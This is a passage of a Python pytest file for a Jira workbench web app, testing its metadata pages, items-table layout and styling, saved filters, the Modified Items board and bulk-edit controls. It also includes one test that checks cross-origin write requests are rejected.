    response = client.get("/meta/versions", params={"project": "SAT"})

    assert '<div class="layout">' in response.text
    assert '<form method="get" class="layout">' not in response.text


def test_meta_write_route_rejects_mismatched_origin(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post(
        "/meta/boards/add",
        data={"project": "SAT", "name": "x"},
        headers={"Origin": "http://evil.example"},
        follow_redirects=False,
    )

    assert response.status_code == 403


def test_meta_page_with_no_projects_shows_placeholder(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta")

    assert response.status_code == 200
    assert "No projects configured" in response.text


def test_meta_page_lists_configured_projects(tmp_path: Path) -> None:
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(key="SAT", default=True),
            ProjectSettings(key="PLAT"),
        )
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/meta")

    assert response.status_code == 200
    assert '<a href="/meta/versions?project=SAT">SAT</a>' in response.text
    assert '<a href="/meta/versions?project=PLAT">PLAT</a>' in response.text


def test_meta_page_lists_freshdesk_when_a_source_is_configured(tmp_path: Path) -> None:
    from jira_workbench.config import FreshdeskSettings

    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True),),
        freshdesk_sources=(FreshdeskSettings(slug="freshdesk", domain="acme", api_key="key"),),
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/meta")

    # Boards, not Versions -- FRESHDESK has no versions/components concept
    # and no working labels page (see _FRESHDESK_META_SECTIONS), so its
    # own default section is Boards, the one that's actually meaningful.
    assert '<a href="/meta/boards?project=FRESHDESK">FRESHDESK</a>' in response.text


def test_meta_page_omits_freshdesk_when_no_source_is_configured(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True),))))

    response = client.get("/meta")

    assert "FRESHDESK" not in response.text


def test_meta_boards_page_offers_the_add_local_board_form_for_freshdesk(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/meta/boards", params={"project": "FRESHDESK"})

    assert response.status_code == 200
    assert 'value="FRESHDESK"' in response.text
    assert "Add local board" in response.text


def test_meta_boards_page_only_offers_boards_in_the_freshdesk_sections_nav(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/meta/boards", params={"project": "FRESHDESK"})

    sidebar = response.text[response.text.index('<label>FRESHDESK</label>') :]
    assert '>Boards</a>' in sidebar
    assert '>Versions</a>' not in sidebar
    assert '>Components</a>' not in sidebar
    assert '>Labels</a>' not in sidebar


def test_meta_versions_page_omits_freshdesk_from_the_pick_a_project_list(tmp_path: Path) -> None:
    # The sidebar's own Projects nav still lists every project (including
    # FRESHDESK, so it stays reachable via Boards) -- only the main
    # content "pick a project to see its Versions" list should skip a
    # project that has nothing to show for this specific section.
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/meta/versions")

    main_content = response.text[response.text.index("<main") :]
    assert '>SAT<' in main_content
    assert "FRESHDESK" not in main_content


def test_meta_versions_page_still_renders_for_freshdesk_via_a_direct_url(tmp_path: Path) -> None:
    # Not linked to anywhere anymore, but a stale bookmark/typed URL
    # shouldn't crash -- it just degrades to the same empty state it
    # always has (see meta_versions_page's own try/except MetadataError).
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/meta/versions", params={"project": "FRESHDESK"})

    assert response.status_code == 200


def test_meta_versions_page_project_nav_sends_freshdesk_to_boards_not_versions(tmp_path: Path) -> None:
    # Switching to FRESHDESK from a Jira project's own Versions page must
    # not preserve "versions" as the target section -- that would land on
    # a page hidden from its own nav (see project_link's own fallback).
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/meta/versions", params={"project": "SAT"})

    assert '<a href="/meta/boards?project=FRESHDESK">FRESHDESK</a>' in response.text


def test_creating_a_freshdesk_scoped_local_board_shows_only_freshdesk_tickets(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    add_response = client.post(
        "/meta/boards/add",
        data={"project": "FRESHDESK", "name": "FD Board", "board_project": "FRESHDESK"},
        follow_redirects=False,
    )
    assert add_response.status_code == 303

    response = client.get("/", params={"active": "0", "board": "FD Board"})

    assert "FD-1" in response.text
    assert "FD-2" in response.text
    assert "SAT-1" not in response.text
    assert "SAT-2" not in response.text


def test_meta_versions_page_renders_versions_for_the_selected_project(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {"project": "SAT", "versions": [{"id": "1", "name": "helm-chart-sa 3.4.0", "released": False}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT"})

    assert response.status_code == 200
    assert "helm-chart-sa 3.4.0" in response.text


def test_meta_components_page_renders_components_for_the_selected_project(tmp_path: Path) -> None:
    write_json(
        tmp_path / "manifest.json",
        {
            "components": [{"component": "helm-chart", "count": 1}],
            "workItems": [{"key": "SAT-1", "project": "SAT", "component": "helm-chart", "status": "To Do"}],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/components", params={"project": "SAT"})

    assert response.status_code == 200
    assert "helm-chart" in response.text


def test_meta_tables_alternate_row_shading_so_action_buttons_are_easy_to_target(tmp_path: Path) -> None:
    # Regression: every row looked identical (just a thin border between
    # them), which made it easy to misclick an Archive/Delete/etc. action
    # on the wrong row once a table ran to more than a few entries.
    write_json(
        tmp_path / "manifest.json",
        {
            "workItems": [
                {"key": "SAT-1", "project": "SAT", "component": "helm-chart", "status": "To Do"},
                {"key": "SAT-2", "project": "SAT", "component": "terraform", "status": "To Do"},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/components", params={"project": "SAT"})

    assert '<table class="meta-table">' in response.text
    assert ".meta-table tbody tr:nth-child(even)" in response.text


def test_meta_components_page_does_not_leak_other_projects_components(tmp_path: Path) -> None:
    # Regression: the manifest's own top-level "components" list is built
    # from the on-disk components/<slug>/<KEY>/ directory structure, which
    # is shared across every synced project -- rendering it unscoped mixed
    # every other project's component values (and their own _unassigned
    # bucket's project-wide counts) into what should have been just SAT's
    # short, real list.
    write_json(
        tmp_path / "manifest.json",
        {
            "workItems": [
                {"key": "SAT-1", "project": "SAT", "component": "helm-chart", "status": "To Do"},
                {"key": "PLAT-1", "project": "PLAT", "component": "plat-only-component", "status": "To Do"},
                {"key": "PLAT-2", "project": "PLAT", "component": "_unassigned", "status": "To Do"},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/components", params={"project": "SAT"})

    assert "helm-chart" in response.text
    assert "plat-only-component" not in response.text


def test_meta_boards_page_renders_boards_for_the_selected_project(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": "1", "name": "SAT board", "supported": True}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert response.status_code == 200
    assert "SAT board" in response.text


def test_meta_boards_page_lists_local_boards_with_their_controls(tmp_path: Path) -> None:
    # Local boards live in board_settings.json, not the project's Jira boards cache; without them the
    # page's delete and enable/disable controls for local boards were unreachable.
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": "1", "name": "SAT board", "supported": True}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    client.post("/meta/boards/add", data={"project": "SAT", "name": "My Filter"}, follow_redirects=False)

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert "SAT board" in response.text
    assert "My Filter" in response.text
    assert 'action="/meta/boards/delete"' in response.text
    assert '<input type="hidden" name="identifier" value="My Filter">' in response.text


def test_meta_boards_page_lists_local_boards_without_a_jira_boards_cache(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    client.post("/meta/boards/add", data={"project": "SAT", "name": "My Filter"}, follow_redirects=False)

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert "My Filter" in response.text
    assert 'action="/meta/boards/delete"' in response.text


def test_meta_boards_page_shows_a_disabled_jira_board_as_inactive(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": "32", "name": "SAT board", "supported": True}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    client.post(
        "/meta/boards/toggle-active",
        data={"project": "SAT", "kind": "jira", "identifier": "32", "active": "0"},
        follow_redirects=False,
    )

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert '<input type="hidden" name="active" value="1">' in response.text
    assert ">Enable</button>" in response.text


def test_meta_section_pages_without_a_project_show_the_project_picker(tmp_path: Path) -> None:
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True),))
    client = TestClient(create_app(tmp_path, config))

    for section in ("versions", "components", "boards"):
        response = client.get(f"/meta/{section}")
        assert response.status_code == 200
        assert f'<a href="/meta/{section}?project=SAT">SAT</a>' in response.text


def test_meta_boards_page_shows_supported_yes_no_and_jql(tmp_path: Path) -> None:
    # Regression: boards have no "supported" key at all (metadata.py stores
    # `unsupportedReason` instead, None when supported) -- the old generic
    # column renderer just printed item.get("supported", "") for every
    # board, which is always blank.
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {
            "project": "SAT",
            "boards": [
                {
                    "id": 1,
                    "name": "SAT board",
                    "type": "simple",
                    "jql": "project = SAT ORDER BY Rank ASC",
                    "unsupportedReason": None,
                },
                {
                    "id": 2,
                    "name": "Weird board",
                    "type": "simple",
                    "jql": "project = SAT AND sprint in openSprints()",
                    "unsupportedReason": "unsupported JQL construct: IN",
                },
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert "<td>Yes</td><td><code>project = SAT ORDER BY Rank ASC</code></td>" in response.text
    assert (
        "<td>No</td><td><code>unsupported JQL construct: IN "
        "(jql: project = SAT AND sprint in openSprints())</code></td>" in response.text
    )


def test_meta_versions_page_filters_by_name(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {
            "project": "SAT",
            "versions": [
                {"id": "1", "name": "helm-chart-sa 3.4.0", "released": False},
                {"id": "2", "name": "kube 1.2.0", "released": False},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT", "q": "kube"})

    assert "kube 1.2.0" in response.text
    assert "helm-chart-sa 3.4.0" not in response.text


def test_meta_versions_page_filter_with_no_matches_shows_a_message(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {"project": "SAT", "versions": [{"id": "1", "name": "helm-chart-sa 3.4.0", "released": False}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT", "q": "nope"})

    assert "No versions match that filter." in response.text


def test_meta_sidebar_shows_project_and_section_nav(tmp_path: Path) -> None:
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True), ProjectSettings(key="PLAT")))
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/meta/boards", params={"project": "SAT"})

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert '<a href="/meta/boards?project=SAT" class="active">SAT</a>' in aside
    assert '<a href="/meta/boards?project=PLAT">PLAT</a>' in aside
    assert '<a href="/meta/versions?project=SAT">Versions</a>' in aside
    assert '<a href="/meta/components?project=SAT">Components</a>' in aside
    assert '<a href="/meta/boards?project=SAT" class="active">Boards</a>' in aside


def test_items_page_shows_type_and_priority_as_icons_not_text(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    # SAT-1/SAT-2 are both type "Task" and priority "Medium", in a writable
    # project -- shown as pill-select widgets (real SVG icon + visible
    # text on the trigger), not as plain table text.
    assert 'class="pill-select-cell"' in response.text
    assert "<svg" in response.text
    assert "Task" in response.text
    assert "Medium" in response.text
    assert response.text.count("<td>Task</td>") == 0
    assert response.text.count("<td>Medium</td>") == 0


def test_items_page_priority_trigger_is_icon_only_with_a_text_tooltip(tmp_path: Path) -> None:
    # Priority's row trigger is icon-only -- no visible "Medium" label,
    # which would either clip in this narrow column or spill into the
    # next one -- but the value is still discoverable on hover via a
    # native title tooltip (see _pill_html's compact=True) rather than
    # being lost entirely.
    client = _synced_client(tmp_path)

    response = client.get("/")

    priority_start = response.text.index('name="field" value="priority"')
    priority_widget = response.text[priority_start : priority_start + 1200]
    trigger_start = priority_widget.index('class="pill-select-trigger"')
    trigger_end = priority_widget.index("</div>", trigger_start)
    trigger_html = priority_widget[trigger_start:trigger_end]
    assert "<svg" in trigger_html
    assert 'title="Medium"' in trigger_html
    assert "<span>Medium</span>" not in trigger_html
    options_html = _icon_select_template_content(response.text, priority_widget[: trigger_end + len("</div>")])
    assert "Medium" in options_html


def test_items_page_type_trigger_is_icon_only_with_a_tooltip(tmp_path: Path) -> None:
    # Type's row trigger is icon-only too, same as Priority -- no visible
    # "Task" label, discoverable via a title tooltip instead.
    client = _synced_client(tmp_path)

    response = client.get("/")

    type_start = response.text.index('name="field" value="type"')
    type_widget = response.text[type_start : type_start + 1200]
    trigger_start = type_widget.index('class="pill-select-trigger"')
    trigger_end = type_widget.index("</div>", trigger_start)
    trigger_html = type_widget[trigger_start:trigger_end]
    assert "<svg" in trigger_html
    assert 'title="Task"' in trigger_html
    assert "<span>Task</span>" not in trigger_html


def test_items_page_columns_have_explicit_widths_so_summary_gets_the_rest(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'class="items-table"' in response.text
    assert "<colgroup>" in response.text
    assert response.text.count("<col") >= 8


def test_items_page_assignee_column_is_narrow_like_priority_not_a_dropdown_width(tmp_path: Path) -> None:
    # Assignee shows an avatar-only trigger now, same as Priority's icon-
    # only trigger -- it shouldn't still reserve the wide column a
    # name-and-icon dropdown used to need.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assignee_start = response.text.index('name="field" value="assignee"')
    assignee_td_start = response.text.rindex("<td", 0, assignee_start)
    assert 'class="pill-select-cell"' in response.text[assignee_td_start : assignee_td_start + 40]


def test_items_page_open_dropdown_is_not_clipped_by_the_row(tmp_path: Path) -> None:
    # .items-table td { overflow: hidden } (added to keep long text from
    # spilling across the fixed-width grid) was clipping the custom icon-
    # select widget's own open dropdown menu too, since that menu is an
    # absolutely-positioned child of the same td that's meant to escape
    # its bounds -- it looked like the dropdown vanished behind the next
    # row instead of opening.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "items-table td:not(.pill-select-cell):not(:has(.pill-select-menu)) { overflow: hidden; }" in response.text


def test_items_page_type_trigger_does_not_spill_into_the_key_column(tmp_path: Path) -> None:
    # Excluding icon-select-cell from the td-level overflow:hidden (see
    # the test above) reopened a second problem: Type's own trigger button
    # is width:auto (see .icon-select-cell .icon-select-trigger) and its
    # label ("Task", "Story", ...) can be wider than the narrow Type
    # column -- with nothing left to clip it, that label visibly spilled
    # into the Key column next to it. The trigger itself (not its td) now
    # clips its own overflow, which doesn't touch the sibling dropdown
    # menu at all.
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert ".icon-select-cell .icon-select-trigger {" in response.text
    trigger_rule_start = response.text.index(".icon-select-cell .icon-select-trigger {")
    trigger_rule = response.text[trigger_rule_start : trigger_rule_start + 700]
    assert "overflow: hidden;" in trigger_rule


def test_items_page_sticky_header_has_a_z_index_above_scrolled_rows(tmp_path: Path) -> None:
    # position: sticky alone doesn't guarantee the header paints above
    # tbody rows once they scroll to the same screen position -- without
    # an explicit z-index, later-in-DOM rows win, and the header looks
    # like the list scrolls right over it instead of staying on top.
    client = _synced_client(tmp_path)

    response = client.get("/")

    th_rule_start = response.text.index("th {")
    th_rule = response.text[th_rule_start : th_rule_start + 200]
    assert "position: sticky" in th_rule
    assert "z-index:" in th_rule


def test_items_page_sticky_header_z_index_does_not_outrank_open_dropdowns(tmp_path: Path) -> None:
    # Regression: the sticky header's own z-index was set to the same
    # value (10) as the sidebar filter's open .checklist popup -- on a
    # tie, later-in-DOM wins, and the header (which comes after the
    # filter form in the page) painted right over an open filter dropdown
    # that happened to scroll to the same screen position, effectively
    # blocking it. The header only needs to beat plain scrolled rows
    # (stacking level 0); it must still lose to any real popup.
    client = _synced_client(tmp_path)

    response = client.get("/")

    th_rule = response.text[response.text.index("th {") :]
    th_z_index = int(re.search(r"z-index:\s*(\d+)", th_rule).group(1))
    checklist_rule = response.text[response.text.index(".checklist {") :]
    checklist_z_index = int(re.search(r"z-index:\s*(\d+)", checklist_rule).group(1))
    icon_menu_rule = response.text[response.text.index(".icon-select-menu {") :]
    icon_menu_z_index = int(re.search(r"z-index:\s*(\d+)", icon_menu_rule).group(1))
    assert th_z_index < checklist_z_index
    assert th_z_index < icon_menu_z_index


def test_items_page_fix_version_column_is_wide_enough_to_read(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    col_widths = re.findall(r'<col style="width: (\d+)px;">', response.text)
    assert col_widths, "expected explicit column widths"
    assert int(col_widths[-1]) >= 150


def test_items_page_assignee_shows_an_avatar_circle(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assignee_start = response.text.index('name="field" value="assignee"')
    assignee_widget = response.text[assignee_start : assignee_start + 1200]
    assert 'class="pill-select"' in assignee_widget
    # SAT-1 is assigned to "Serge Colle" -- initials "SC" on a colored
    # circle, not plain name text with no icon.
    assert 'class="avatar-circle"' in assignee_widget
    assert ">SC<" in assignee_widget
    trigger_start = assignee_widget.index('class="pill-select-trigger"')
    trigger_end = assignee_widget.index("</div>", trigger_start)
    trigger_html = assignee_widget[trigger_start:trigger_end]
    # The trigger is avatar-only -- no visible "Serge Colle" name text,
    # which would spill this narrow column into the next one -- but it's
    # still on the pill's own title tooltip (see _pill_html compact=True).
    assert 'title="Serge Colle"' in trigger_html
    assert "<span>Serge Colle</span>" not in trigger_html
    options_html = _icon_select_template_content(response.text, assignee_widget[: trigger_end + len("</div>")])
    assert ">Serge Colle<" in options_html


def test_items_page_assignee_shows_a_real_photo_when_jira_has_one(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    issue_path = next((tmp_path / "components").glob("*/SAT-1/issue.json"))
    issue = read_json(issue_path)
    issue["fields"]["assignee"] = {
        "displayName": "Serge Colle",
        "avatarUrls": {"32x32": "https://example.com/serge-32.png"},
    }
    write_json(issue_path, issue)
    build_manifest(tmp_path)

    response = client.get("/")

    # SAT-2 shares the same assignee name but has no avatarUrls of its own
    # -- scope the search to SAT-1's own row so a match there can't be
    # mistaken for SAT-2's initials-fallback widget.
    row_start = response.text.index(">SAT-1<")
    row_end = response.text.index("</tr>", row_start)
    assignee_start = response.text.index('name="field" value="assignee"', row_start, row_end)
    assignee_widget = response.text[assignee_start : assignee_start + 1200]
    trigger_start = assignee_widget.index('class="pill-select-trigger"')
    trigger_end = assignee_widget.index("</div>", trigger_start)
    # The photo is only known for the CURRENT assignee (from the manifest) --
    # shown on the trigger -- while the option row for that same name (and
    # any other candidate) still falls back to plain initials.
    assert '<img class="avatar-circle" src="https://example.com/serge-32.png"' in assignee_widget[trigger_start:trigger_end]


def test_items_page_unassigned_shows_a_grey_person_circle(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_json(
        tmp_path / "components/other/SAT-3/issue.json",
        {"key": "SAT-3", "fields": {"summary": "Unassigned one", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)

    response = client.get("/")

    row_start = response.text.index(">SAT-3<")
    section = response.text[row_start : response.text.index("</tr>", row_start)]
    assert 'class="avatar-circle avatar-unassigned"' in section


def test_items_page_blanks_out_unassigned_component_sentinel(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    # SAT-2 has no component -- the raw "_unassigned" on-disk sentinel is a
    # legitimate filter *value* (still present as a checkbox's value=...
    # attribute, matching the TUI's own Filters screen), but must never
    # leak as visible text: not in the table body, and shown as
    # "(unassigned)" rather than raw in the filter panel's checkbox label.
    tbody = response.text[response.text.index("<tbody>") : response.text.index("</tbody>")]
    assert "_unassigned" not in tbody
    assert '<input type="checkbox" name="component" value="_unassigned">' in response.text
    assert "> (unassigned)<span" in response.text


def test_items_page_with_no_query_at_all_uses_config_view_defaults(tmp_path: Path) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        view_component=("API Team",),
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    assert "SAT-1" in response.text
    assert "SAT-2" not in response.text


def test_items_page_explicit_query_overrides_config_view_defaults(tmp_path: Path) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        view_component=("API Team",),
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/", params={"component": ""})

    # An explicit (even empty) query param means "the form was submitted" --
    # config's saved default must not silently reassert itself.
    assert "SAT-1" in response.text
    assert "SAT-2" in response.text


def test_save_filter_persists_to_config_and_redirects(tmp_path: Path) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    config_path = tmp_path / "config.toml"
    client = TestClient(create_app(tmp_path, WorkbenchConfig(), config_path))

    response = client.post(
        "/save-filter",
        data={"component": "API Team", "pattern": "", "active": "1"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "component=API+Team" in response.headers["location"] or "component=API%20Team" in response.headers["location"]
    from jira_workbench.config import load_config

    saved = load_config(config_path)
    assert saved.view_component == ("API Team",)
    assert saved.view_active is True


def test_save_filter_without_config_path_returns_400(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig(), None))

    response = client.post("/save-filter", data={"component": "API Team"})

    assert response.status_code == 400


def test_items_page_priority_column_has_pr_header(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert "<th><a" in response.text
    assert ">Pr<" in response.text or ">Pr ▲<" in response.text


def test_items_page_shows_unset_priority_as_a_distinct_dash_not_blank(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {"summary": "No priority here", "issuetype": {"name": "Task"}, "status": {"name": "Open"}},
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    # SAT isn't registered read-only, so this renders as the pill-select
    # widget -- an unset value shows a plain "(none)" placeholder pill
    # (see _pill_select_div_html), not the old bespoke muted-dash icon
    # each field previously had to render for itself.
    priority_start = response.text.index('name="field" value="priority"')
    priority_widget = response.text[priority_start : priority_start + 900]
    assert '<span class="pill-select-empty">(none)</span>' in priority_widget


def test_items_page_sorts_by_priority_when_column_header_clicked(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "Low one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "priority": {"name": "Low"},
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "Highest one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "priority": {"name": "Highest"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"sort": "priority", "dir": "asc"})

    assert response.text.index("SAT-2") < response.text.index("SAT-1")  # Highest sorts before Low


def _write_board_cache(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {
            "project": "SAT",
            "boards": [
                {
                    "id": 1,
                    "name": "SAT board",
                    "predicate": {"op": "eq", "field": "component", "value": "helm-chart"},
                }
            ],
        },
    )
    from jira_workbench.db import recompute_board_membership

    recompute_board_membership(tmp_path)


def test_items_page_modified_board_appears_first_in_the_board_dropdown(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    board_select_start = aside.index('id="sidebar-board"')
    board_select = aside[board_select_start : aside.index("</select>", board_select_start)]
    assert '>Modified Items</option>' in board_select


def test_items_page_modified_board_shows_only_locally_modified_items(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/", params={"board": "Modified Items"})

    assert "SAT-1" in response.text
    assert "SAT-2" not in response.text


def test_items_page_modified_board_always_shows_a_done_modified_item(tmp_path: Path) -> None:
    # Regression: Active-only defaults on when switching to any board --
    # right for a real board, but the synthetic Modified Items board
    # exists specifically to review pending local edits, and a very
    # common edit is marking something Done/Closed. Active/archived
    # filtering is hard-bypassed for this board (not just defaulted off),
    # so a modified item always shows regardless of its own status.
    client = _synced_client(tmp_path)
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")
    set_field(tmp_path, "SAT-1", "status", "Done")

    response = client.get("/", params={"board": "Modified Items"})

    assert "SAT-1" in response.text
    # The checkboxes are hidden outright on this board, not merely
    # unchecked -- they'd have no effect here (see the filter form's own
    # docstring comment), so leaving them visible would be misleading.
    assert 'name="active" value="1"' not in response.text
    assert 'name="show_archived" value="1"' not in response.text


def test_items_page_modified_board_shows_a_revert_button_in_the_bulk_edit_bar(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/", params={"board": "Modified Items"})

    assert 'formaction="/items/bulk-revert"' in response.text
    assert "jiraWbBulkRevertConfirm" in response.text


def test_items_page_default_board_does_not_show_a_revert_button(tmp_path: Path) -> None:
    # Revert is specific to the Modified Items board -- a plain selection
    # elsewhere is a mix of editable rows in general, not "these are all
    # locally modified", so a one-click "discard the lot" doesn't apply.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/")

    assert 'formaction="/items/bulk-revert"' not in response.text


def test_items_page_modified_board_always_shows_an_archived_fix_version_item(tmp_path: Path) -> None:
    # Same bypass, for the archived-item exclusion instead of Active-only
    # -- a modified item tagged with an archived fix version for reasons
    # unrelated to the pending edit must still show up for review.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "tagged archived",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "old-version"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(tmp_path, "SAT", [{"id": "1", "name": "old-version", "released": True, "archived": True}])
    set_field(tmp_path, "SAT-1", "summary", "Edited summary")
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "Modified Items"})

    assert "SAT-1" in response.text


def test_items_page_modified_board_is_always_a_flat_list(tmp_path: Path) -> None:
    # No Active/Backlog split and no swimlane grouping for this board, even
    # if a swimlane/board_scope happens to still be set from before.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get(
        "/", params={"board": "Modified Items", "swimlane": "component", "board_scope": "active"}
    )

    assert 'class="swimlane-header"' not in response.text
    assert 'class="swimlane-header section-header"' not in response.text


def test_items_page_modified_board_hides_scope_and_swimlane_selects(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"board": "Modified Items"})

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert 'id="sidebar-board-scope"' not in aside
    assert 'id="sidebar-swimlane"' not in aside


def test_items_page_shows_a_badge_only_on_modified_rows(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/")

    sat1_start = response.text.index(">SAT-1<")
    sat2_start = response.text.index(">SAT-2<")
    assert "modified-badge" in response.text[sat1_start : sat1_start + 200]
    assert "modified-badge" not in response.text[sat2_start : sat2_start + 200]


def test_items_page_bulk_select_checkbox_present_for_editable_rows(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert f'<input type="checkbox" name="keys" value="SAT-1" form="{BULK_EDIT_FORM_ID}"' in response.text
    assert f'<input type="checkbox" name="keys" value="SAT-2" form="{BULK_EDIT_FORM_ID}"' in response.text
    assert '<input type="checkbox" id="bulk-select-all" onclick="jiraWbBulkToggleAll(this)"' in response.text


def test_items_page_bulk_select_checkbox_absent_for_read_only_rows(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))

    response = client.get("/")

    assert 'name="keys"' not in response.text
    assert 'id="bulk-select-all"' not in response.text
    # No bulk-edit bar/form at all -- nothing on this page could ever be
    # bulk-edited, so offering the controls would just be a dead end. The
    # shared CSS rule (present on every page, gated on nothing) still
    # mentions the form id in its own comment, so this checks for the
    # actual <form> tag specifically, not the bare id substring anywhere.
    assert f'<form id="{BULK_EDIT_FORM_ID}"' not in response.text


def test_items_page_bulk_edit_bar_present_with_all_five_fields(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert f'<form id="{BULK_EDIT_FORM_ID}" method="post" action="/items/bulk-fields"' in response.text
